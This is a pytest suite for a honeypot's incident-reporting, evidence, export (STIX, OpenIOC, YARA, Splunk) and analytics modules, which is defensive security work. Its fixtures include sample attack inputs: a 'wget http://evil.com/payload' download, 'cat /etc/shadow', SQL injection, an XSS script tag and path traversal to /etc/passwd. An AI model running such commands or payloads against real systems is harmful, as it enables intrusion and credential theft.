"""Tests for the Honeypot reporting and analytics modules."""

from __future__ import annotations

import json
from datetime import datetime, timezone
from typing import Any, Dict, List
from unittest.mock import MagicMock

import pytest
from pytest import MonkeyPatch

from honeypot.reporting import (
    AnalyticsEngine,
    EvidenceCollector,
    ExportFormats,
    IncidentReport,
    TimelineBuilder,
)


_NOW = datetime.now(timezone.utc)


def _make_attack(
    attack_id: int = 1,
    service: str = "SSH",
    src_ip: str = "10.0.0.1",
    username: str = "root",
    password: str = "admin",
    payload: str = "",
    request_path: str = "",
    session_id: str | None = None,
    user_agent: str = "curl/8.0",
) -> dict:
    return {
        "id": attack_id,
        "timestamp": _NOW.isoformat(),
        "service": service,
        "session_id": session_id or f"sess-{attack_id}",
        "src_ip": src_ip,
        "src_port": 54321,
        "username": username,
        "password": password,
        "payload": payload,
        "request_path": request_path,
        "user_agent": user_agent,
        "raw_data": "",
    }


def _make_mock_db(attacks: List[dict] | None = None) -> MagicMock:
    db = MagicMock()
    db.get_recent_attacks.return_value = attacks if attacks is not None else [_make_attack()]
    db.db_path = ":memory:"
    return db


class TestIncidentReport:
    def test_generate_report_basic(self) -> None:
        db = _make_mock_db()
        report = IncidentReport(db)
        result = report.generate_report(1)
        assert result["attack_id"] == 1
        assert result["report_id"].startswith("IR-")
        assert "executive_summary" in result
        assert "timeline" in result
        assert "indicators_of_compromise" in result
        assert "recommendations" in result
        assert result["severity"] in ("low", "medium", "high", "critical")

    def test_generate_report_not_found(self) -> None:
        db = _make_mock_db()
        report = IncidentReport(db)
        result = report.generate_report(999)
        assert "error" in result

    def test_generate_report_http_sql_injection(self) -> None:
        attack = _make_attack(2, "HTTP", "1.2.3.4", payload="SELECT * FROM users")
        db = _make_mock_db([attack])
        report = IncidentReport(db)
        result = report.generate_report(2)
        assert result["incident_type"] == "sql_injection"

    def test_generate_report_http_xss(self) -> None:
        attack = _make_attack(3, "HTTP", "1.2.3.5", payload="<script>alert(1)</script>")
        db = _make_mock_db([attack])
        report = IncidentReport(db)
        assert report.generate_report(3)["incident_type"] == "xss_attempt"

    def test_generate_report_path_traversal(self) -> None:
        attack = _make_attack(4, "HTTP", "1.2.3.6", request_path="../../../etc/passwd")
        db = _make_mock_db([attack])
        report = IncidentReport(db)
        assert report.generate_report(4)["incident_type"] == "path_traversal"

    def test_generate_report_command_injection(self) -> None:
        attack = _make_attack(5, "HTTP", "1.2.3.7", payload="cmd=ls -la")
        db = _make_mock_db([attack])
        report = IncidentReport(db)
        assert report.generate_report(5)["incident_type"] == "command_injection"

    def test_generate_report_ssh_bruteforce(self) -> None:
        attack = _make_attack(6, "SSH", "1.2.3.8", username="test", password="guess")
        db = _make_mock_db([attack])
        report = IncidentReport(db)
        assert report.generate_report(6)["incident_type"] == "brute_force_login"

    def test_generate_report_default_credential(self) -> None:
        attack = _make_attack(7, "SSH", "1.2.3.9", username="admin", password="password")
        db = _make_mock_db([attack])
        report = IncidentReport(db)
        assert report.generate_report(7)["incident_type"] == "default_credential_attempt"

    def test_generate_report_ftp(self) -> None:
        attack = _make_attack(8, "FTP", "1.2.3.10")
        db = _make_mock_db([attack])
        report = IncidentReport(db)
        assert report.generate_report(8)["incident_type"] == "ftp_enumeration"

    def test_generate_report_with_intel(self) -> None:
        intel = MagicMock()
        intel.score_attack.return_value = {"overall_score": 85, "severity": "critical", "confidence": 0.9}
        db = _make_mock_db()
        report = IncidentReport(db, intel_module=intel)
        result = report.generate_report(1)
        assert result["threat_score"] == 85

    def test_generate_report_with_geoip(self) -> None:
        geo = MagicMock()
        geo.lookup.return_value = {"country": "RU", "city": "Moscow", "isp": "SomeISP"}
        db = _make_mock_db()
        report = IncidentReport(db, geoip_service=geo)
        result = report.generate_report(1)
        assert result["attribution"]["country"] == "RU"

    def test_generate_session_report(self) -> None:
        db = _make_mock_db([_make_attack(1), _make_attack(2)])
        report = IncidentReport(db)
        session_data = {"session_id": "sess-1", "events": [_make_attack(1), _make_attack(2)]}
        result = report.generate_session_report(session_data)
        assert result["session_id"] == "sess-1"
        assert result["report_id"].startswith("SR-")

    def test_generate_session_report_no_events(self) -> None:
        db = _make_mock_db()
        report = IncidentReport(db)
        result = report.generate_session_report({"session_id": "sess-1"})
        assert "session_id" in result

    def test_generate_summary_report(self) -> None:
        db = _make_mock_db([_make_attack(1), _make_attack(2, "HTTP")])
        report = IncidentReport(db)
        result = report.generate_summary_report([1, 2])
        assert result["report_id"].startswith("SUM-")
        assert result["attack_count"] == 2

    def test_generate_summary_report_missing_ids(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        report = IncidentReport(db)
        result = report.generate_summary_report([1, 999])
        assert result["attack_count"] == 1

    def test_to_json(self) -> None:
        report_dict = {"report_id": "IR-TEST", "severity": "low"}
        json_str = IncidentReport.to_json(report_dict)
        parsed = json.loads(json_str)
        assert parsed["report_id"] == "IR-TEST"

    def test_to_html(self) -> None:
        report = {
            "report_id": "IR-001",
            "executive_summary": "Test",
            "severity": "critical",
            "incident_type": "brute_force_login",
            "generated_at": "2025-01-01T00:00:00",
            "threat_score": 85,
            "timeline": [],
            "indicators_of_compromise": [],
            "mitre_techniques": [],
            "recommendations": ["Block IP"],
        }
        html = IncidentReport.to_html(report)
        assert "<!DOCTYPE html>" in html
        assert "IR-001" in html
        assert "Block IP" in html
        assert "CRITICAL" in html


class TestEvidenceCollector:
    def test_collect_attack_evidence(self) -> None:
        db = _make_mock_db()
        collector = EvidenceCollector()
        evidence = collector.collect_attack_evidence(1, db)
        assert evidence["attack_id"] == 1
        assert evidence["evidence_id"].startswith("EVI-")
        assert "evidence_hash" in evidence
        assert "chain_of_custody" not in evidence  # internal log

    def test_collect_attack_evidence_not_found(self) -> None:
        db = _make_mock_db()
        collector = EvidenceCollector()
        result = collector.collect_attack_evidence(999, db)
        assert "error" in result

    def test_collect_attack_evidence_hash(self) -> None:
        db = _make_mock_db()
        collector = EvidenceCollector()
        e1 = collector.collect_attack_evidence(1, db)
        e2 = collector.collect_attack_evidence(1, db)
        assert isinstance(e1["evidence_hash"], str)
        assert len(e1["evidence_hash"]) == 64

    def test_collect_session_evidence(self) -> None:
        db = _make_mock_db([_make_attack(1, session_id="sess-X"), _make_attack(2, session_id="sess-X")])
        collector = EvidenceCollector()
        evidence = collector.collect_session_evidence("sess-X", db)
        assert evidence["session_id"] == "sess-X"
        assert evidence["attack_count"] >= 2

    def test_collect_session_evidence_empty(self) -> None:
        db = _make_mock_db([])
        collector = EvidenceCollector()
        evidence = collector.collect_session_evidence("sess-none", db)
        assert evidence["attack_count"] == 0

    def test_package_evidence_zip(self) -> None:
        pkg = EvidenceCollector.package_evidence({"evidence_id": "EVI-001"}, "zip")
        assert pkg["format"] == "zip"
        assert pkg["evidence_id"] == "EVI-001"
        assert pkg["simulated"] is True

    def test_package_evidence_tar(self) -> None:
        pkg = EvidenceCollector.package_evidence({"evidence_id": "EVI-002"}, "tar")
        assert pkg["format"] == "tar"

    def test_generate_evidence_hash(self) -> None:
        h1 = EvidenceCollector.generate_evidence_hash({"a": 1})
        h2 = EvidenceCollector.generate_evidence_hash({"a": 1})
        h3 = EvidenceCollector.generate_evidence_hash({"a": 2})
        assert h1 == h2
        assert h1 != h3

    def test_get_evidence_chain_of_custody(self) -> None:
        db = _make_mock_db()
        collector = EvidenceCollector()
        ev = collector.collect_attack_evidence(1, db)
        custody = collector.get_evidence_chain_of_custody(ev["evidence_id"])
        assert len(custody) == 1
        assert custody[0]["action"] == "collected"

    def test_get_evidence_chain_of_custody_missing(self) -> None:
        collector = EvidenceCollector()
        assert collector.get_evidence_chain_of_custody("NONEXISTENT") == []


class TestExportFormats:
    def test_to_stix(self) -> None:
        data = _make_attack(1, src_ip="10.0.0.1", service="SSH")
        result = ExportFormats.to_stix(data)
        parsed = json.loads(result)
        assert parsed["type"] == "bundle"
        assert parsed["spec_version"] == "2.1"
        types = [o["type"] for o in parsed["objects"]]
        assert "identity" in types
        assert "observed-data" in types
        assert "indicator" in types
        assert "attack-pattern" in types
        assert "campaign" in types

    def test_to_openioc(self) -> None:
        data = _make_attack(1, src_ip="10.0.0.1", username="root", payload="wget http://evil.com/payload")
        result = ExportFormats.to_openioc(data)
        assert "<?xml" in result
        assert "10.0.0.1" in result
        assert "root" in result
        assert "evil.com" in result
        assert "OpenIOC" in result or "ioc" in result.lower()

    def test_to_yara(self) -> None:
        data = _make_attack(1, payload="cat /etc/shadow")
        result = ExportFormats.to_yara(data, "custom_rule")
        assert "rule custom_rule" in result
        assert "/etc/shadow" in result

    def test_to_yara_empty_payload(self) -> None:
        data = _make_attack(1, payload="", username="")
        result = ExportFormats.to_yara(data, "empty_rule")
        assert "rule empty_rule" in result

    def test_to_csv(self) -> None:
        attacks = [_make_attack(1, src_ip="10.0.0.1"), _make_attack(2, src_ip="10.0.0.2")]
        csv_out = ExportFormats.to_csv(attacks)
        assert "timestamp,service,src_ip" in csv_out
        assert "10.0.0.1" in csv_out
        assert "10.0.0.2" in csv_out

    def test_to_csv_empty(self) -> None:
        csv_out = ExportFormats.to_csv([])
        assert csv_out.startswith("timestamp")

    def test_to_json(self) -> None:
        attacks = [_make_attack(1)]
        json_out = ExportFormats.to_json(attacks)
        parsed = json.loads(json_out)
        assert len(parsed) == 1
        assert parsed[0]["id"] == 1

    def test_to_pdf(self) -> None:
        data = _make_attack(1, src_ip="10.0.0.99")
        html = ExportFormats.to_pdf(data)
        assert "<!DOCTYPE html>" in html
        assert "10.0.0.99" in html
        assert "Honeypot Attack Report" in html

    def test_to_splunk(self) -> None:
        data = _make_attack(1, src_ip="10.0.0.1", service="HTTP")
        splunk = ExportFormats.to_splunk(data)
        parsed = json.loads(splunk)
        assert parsed["sourcetype"] == "honeypot:attack"
        assert parsed["event"]["src_ip"] == "10.0.0.1"

    def test_to_csve(self) -> None:
        attacks = [_make_attack(1, payload="wget http://evil.com")]
        iocs = [{"ioc_type": "url", "value": "http://evil.com", "severity": "high"}]
        csv_out = ExportFormats.to_csve(attacks, iocs)
        assert "ioc_type,ioc_value,ioc_severity" in csv_out

    def test_export_all(self) -> None:
        data = _make_attack(1, src_ip="10.0.0.1")
        exports = ExportFormats.export_all(data, "test_report")
        assert "test_report.json" in exports
        assert "test_report.csv" in exports
        assert "test_report.stix.json" in exports
        assert "test_report.openioc.xml" in exports
        assert "test_report.yar" in exports
        assert "test_report.html" in exports
        assert "test_report.splunk.json" in exports


class TestAnalyticsEngine:
    def test_get_attack_trends(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        engine = AnalyticsEngine(db)
        trends = engine.get_attack_trends(7)
        assert "labels" in trends
        assert "daily_counts" in trends
        assert trends["total"] >= 1

    def test_get_attack_trends_no_data(self) -> None:
        db = _make_mock_db([])
        engine = AnalyticsEngine(db)
        trends = engine.get_attack_trends(7)
        assert trends["total"] == 0

    def test_get_service_breakdown(self) -> None:
        attacks = [_make_attack(1, service="SSH"), _make_attack(2, service="HTTP")]
        db = _make_mock_db(attacks)
        engine = AnalyticsEngine(db)
        breakdown = engine.get_service_breakdown()
        assert breakdown["total"] == 2
        assert len(breakdown["services"]) >= 2

    def test_get_service_breakdown_empty(self) -> None:
        db = _make_mock_db([])
        engine = AnalyticsEngine(db)
        breakdown = engine.get_service_breakdown()
        assert breakdown["total"] == 0

    def test_get_top_attackers(self) -> None:
        attacks = [_make_attack(1, src_ip="10.0.0.1"), _make_attack(2, src_ip="10.0.0.2"), _make_attack(3, src_ip="10.0.0.1")]
        db = _make_mock_db(attacks)
        engine = AnalyticsEngine(db)
        top = engine.get_top_attackers(10)
        assert len(top) == 2
        assert top[0]["ip"] == "10.0.0.1"
        assert top[0]["count"] == 2
        assert top[1]["count"] == 1

    def test_get_top_attackers_empty(self) -> None:
        db = _make_mock_db([])
        engine = AnalyticsEngine(db)
        assert engine.get_top_attackers() == []

    def test_get_attack_patterns(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        engine = AnalyticsEngine(db)
        patterns = engine.get_attack_patterns()
        assert "hourly_distribution" in patterns
        assert len(patterns["hourly_distribution"]) == 24
        assert "source_patterns" in patterns
        assert "payload_patterns" in patterns

    def test_get_attack_patterns_empty(self) -> None:
        db = _make_mock_db([])
        engine = AnalyticsEngine(db)
        patterns = engine.get_attack_patterns()
        assert sum(patterns["hourly_distribution"]) == 0

    def test_get_geographic_distribution(self) -> None:
        geo = MagicMock()
        geo.lookup.return_value = {"country": "US"}
        db = _make_mock_db([_make_attack(1)])
        engine = AnalyticsEngine(db)
        dist = engine.get_geographic_distribution(geo)
        assert dist["total"] == 1
        assert "US" in dist["countries"]

    def test_get_geographic_distribution_empty(self) -> None:
        geo = MagicMock()
        geo.lookup.return_value = {"country": "US"}
        db = _make_mock_db([])
        engine = AnalyticsEngine(db)
        dist = engine.get_geographic_distribution(geo)
        assert dist["total"] == 0

    def test_get_threat_trends(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        engine = AnalyticsEngine(db)
        trends = engine.get_threat_trends()
        assert "dates" in trends
        assert "average_scores" in trends
        assert "trend_direction" in trends

    def test_get_threat_trends_empty(self) -> None:
        db = _make_mock_db([])
        engine = AnalyticsEngine(db)
        trends = engine.get_threat_trends()
        assert trends["trend_direction"] == "stable"

    def test_get_risk_score(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        engine = AnalyticsEngine(db)
        score = engine.get_risk_score()
        assert 0 <= score <= 100

    def test_get_risk_score_empty(self) -> None:
        db = _make_mock_db([])
        engine = AnalyticsEngine(db)
        assert engine.get_risk_score() == 0

    def test_get_peak_attack_times(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        engine = AnalyticsEngine(db)
        peaks = engine.get_peak_attack_times()
        assert len(peaks) >= 1
        assert "hour" in peaks[0]
        assert "count" in peaks[0]

    def test_get_peak_attack_times_empty(self) -> None:
        db = _make_mock_db([])
        engine = AnalyticsEngine(db)
        assert engine.get_peak_attack_times() == []

    def test_get_slow_attack_patterns(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        engine = AnalyticsEngine(db)
        result = engine.get_slow_attack_patterns()
        assert "suspicious_ips" in result
        assert "analysis" in result

    def test_get_automation_stats(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        engine = AnalyticsEngine(db)
        stats = engine.get_automation_stats()
        assert "automated_count" in stats
        assert "manual_count" in stats
        assert "automation_ratio" in stats
        assert 0 <= stats["automation_ratio"] <= 1

    def test_get_intelligence_summary(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        engine = AnalyticsEngine(db)
        summary = engine.get_intelligence_summary()
        assert "overview" in summary
        assert "trends" in summary
        assert "service_breakdown" in summary
        assert "top_attackers" in summary
        assert "recommendations" in summary

    def test_get_search_results_basic(self) -> None:
        db = _make_mock_db([_make_attack(1, src_ip="10.0.0.99")])
        engine = AnalyticsEngine(db)
        results = engine.get_search_results("10.0.0.99")
        assert results["total"] == 1

    def test_get_search_results_no_match(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        engine = AnalyticsEngine(db)
        results = engine.get_search_results("nonexistent")
        assert results["total"] == 0

    def test_get_search_results_with_filters(self) -> None:
        db = _make_mock_db([_make_attack(1, service="SSH"), _make_attack(2, service="HTTP")])
        engine = AnalyticsEngine(db)
        results = engine.get_search_results("", filters={"service": "HTTP"})
        assert results["total"] == 1

    def test_get_search_results_pagination(self) -> None:
        attacks = [_make_attack(i) for i in range(10)]
        db = _make_mock_db(attacks)
        engine = AnalyticsEngine(db)
        results = engine.get_search_results("", filters={"page": 1, "per_page": 5})
        assert results["per_page"] == 5
        assert results["total_pages"] >= 2


class TestTimelineBuilder:
    def test_build_timeline(self) -> None:
        attack = _make_attack(1, src_ip="10.0.0.1", username="root", payload="ls -la")
        db = _make_mock_db([attack])
        builder = TimelineBuilder(db)
        events = builder.build_timeline(1)
        assert len(events) >= 2  # connection + login + payload
        assert events[0]["event"] == "connection_initiated"
        event_names = [e["event"] for e in events]
        assert "login_attempt" in event_names
        assert "payload_received" in event_names

    def test_build_timeline_not_found(self) -> None:
        db = _make_mock_db()
        builder = TimelineBuilder(db)
        assert builder.build_timeline(999) == []

    def test_build_timeline_with_request_path(self) -> None:
        attack = _make_attack(1, service="HTTP", request_path="/admin", user_agent="Mozilla/5.0")
        db = _make_mock_db([attack])
        builder = TimelineBuilder(db)
        events = builder.build_timeline(1)
        event_names = [e["event"] for e in events]
        assert "request_received" in event_names
        assert "user_agent" in event_names

    def test_build_session_timeline(self) -> None:
        attacks = [
            _make_attack(1, session_id="multi", username="root"),
            _make_attack(2, session_id="multi", username="root", payload="whoami"),
        ]
        db = _make_mock_db(attacks)
        builder = TimelineBuilder(db)
        events = builder.build_session_timeline("multi")
        assert len(events) >= 4

    def test_build_session_timeline_empty(self) -> None:
        db = _make_mock_db([])
        builder = TimelineBuilder(db)
        assert builder.build_session_timeline("none") == []

    def test_build_daily_timeline(self) -> None:
        attack = _make_attack(1)
        db = _make_mock_db([attack])
        builder = TimelineBuilder(db)
        events = builder.build_daily_timeline(_NOW.strftime("%Y-%m-%d"))
        assert len(events) >= 1

    def test_build_daily_timeline_no_match(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        builder = TimelineBuilder(db)
        assert builder.build_daily_timeline("1999-01-01") == []

    def test_build_campaign_timeline(self) -> None:
        db = _make_mock_db([_make_attack(1)])
        builder = TimelineBuilder(db)
        events = builder.build_campaign_timeline([_make_attack(1), _make_attack(2)])
        assert len(events) >= 2

    def test_build_campaign_timeline_without_ids(self) -> None:
        db = _make_mock_db([])
        builder = TimelineBuilder(db)
        events = builder.build_campaign_timeline([
            {"src_ip": "1.2.3.4", "service": "SSH", "timestamp": "2025-01-01T00:00:00"},
        ])
        assert len(events) == 1
        assert events[0]["event"] == "campaign_attack"

    def test_to_html(self) -> None:
        timeline = [
            {"timestamp": "2025-01-01T00:00:00", "event": "test", "type": "network", "detail": "test detail"},
        ]
        html = TimelineBuilder.to_html(timeline)
        assert "<!DOCTYPE html>" in html
        assert "test detail" in html

    def test_to_html_empty(self) -> None:
        html = TimelineBuilder.to_html([])
        assert "No timeline events" in html

    def test_find_adjacent_events(self) -> None:
        timeline = [
            {"timestamp": "2025-01-01T00:00:00", "event": "a"},
            {"timestamp": "2025-01-01T00:00:05", "event": "b"},
            {"timestamp": "2025-01-01T01:00:00", "event": "c"},
        ]
        clusters = TimelineBuilder.find_adjacent_events(timeline, 60)
        assert len(clusters) == 2
        assert len(clusters[0]) == 2
        assert len(clusters[1]) == 1

    def test_find_adjacent_events_empty(self) -> None:
        assert TimelineBuilder.find_adjacent_events([], 60) == []

    def test_get_timeline_stats(self) -> None:
        timeline = [
            {"timestamp": "2025-01-01T00:00:00", "type": "network"},
            {"timestamp": "2025-01-01T00:01:00", "type": "authentication"},
        ]
        stats = TimelineBuilder.get_timeline_stats(timeline)
        assert stats["total_events"] == 2
        assert stats["duration_seconds"] == 60.0
        assert stats["event_types"]["network"] == 1

    def test_get_timeline_stats_empty(self) -> None:
        stats = TimelineBuilder.get_timeline_stats([])
        assert stats["total_events"] == 0
        assert stats["duration_seconds"] == 0

    def test_get_timeline_stats_single_event(self) -> None:
        timeline = [{"timestamp": "2025-01-01T00:00:00", "type": "network"}]
        stats = TimelineBuilder.get_timeline_stats(timeline)
        assert stats["total_events"] == 1
        assert stats["duration_seconds"] == 0
